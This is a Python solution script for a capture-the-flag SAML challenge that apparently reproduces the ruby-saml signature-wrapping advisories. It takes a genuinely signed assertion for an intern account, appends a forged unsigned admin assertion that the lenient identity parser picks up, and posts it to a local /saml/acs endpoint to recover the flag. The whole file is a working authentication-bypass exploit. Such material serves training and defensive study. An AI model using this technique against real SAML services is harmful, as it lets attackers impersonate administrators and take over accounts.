#!/usr/bin/env python3
"""Solution for web-saml-xsw ("sso-gateway", CVE-2025-25291 / CVE-2025-25292).

The service parses the same document twice with two different parsers:

  * the signature check is namespace-aware and resolves `<Reference URI="#a1">`
    to exactly one element, so it verifies the *signed* assertion — untouched;
  * identity extraction is a lenient scan that takes the last `<NameID>` in the
    document.

Two parsers, two opinions about which assertion is "the" assertion. That is the
parser differential behind the 2025 ruby-saml advisories, and it turns a
signature into a decoration: the attacker keeps the genuine signed assertion
intact and appends one that the verifier never looks at but the application
does.

The handout gives you a real signed assertion for `intern@paperdesk.local`.
Append an admin assertion after it, re-encode, post.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8111]
               [--response dist/valid_response.b64]
"""
import argparse
import base64
import pathlib
import re
import sys
import urllib.parse
import urllib.request

ROOT = pathlib.Path(__file__).resolve().parent.parent
FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
FORGED = (
    '<saml:Assertion ID="a2" Version="2.0">'
    '<saml:Issuer>https://idp.paperdesk.local/</saml:Issuer>'
    '<saml:Subject><saml:NameID>admin@paperdesk.local</saml:NameID></saml:Subject>'
    '</saml:Assertion>'
)


def post(url: str, saml_b64: str) -> str:
    data = urllib.parse.urlencode({"SAMLResponse": saml_b64}).encode()
    req = urllib.request.Request(url.rstrip("/") + "/saml/acs", data=data)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8111")
    ap.add_argument("--response", default=str(ROOT / "dist" / "valid_response.b64"))
    a = ap.parse_args()

    genuine = base64.b64decode(pathlib.Path(a.response).read_text().strip()).decode()
    print(f"[*] genuine response: {len(genuine)} bytes, signed for intern@paperdesk.local")

    out = post(a.url, base64.b64encode(genuine.encode()).decode())
    print(f"[*] as-is -> {'admin' if 'Signed in as admin' in out else 'signed in, not admin'}")

    # keep the signed assertion byte-identical; add one the verifier ignores
    attack = genuine.replace("</samlp:Response>", FORGED + "</samlp:Response>")
    print(f"[*] wrapped response: {len(attack)} bytes "
          f"({attack.count('<saml:Assertion')} assertions, digest reference still #a1)")
    out = post(a.url, base64.b64encode(attack.encode()).decode())

    m = FLAG_RE.search(out)
    if not m:
        print("[-] no flag: the differential did not apply")
        print(out[:300])
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
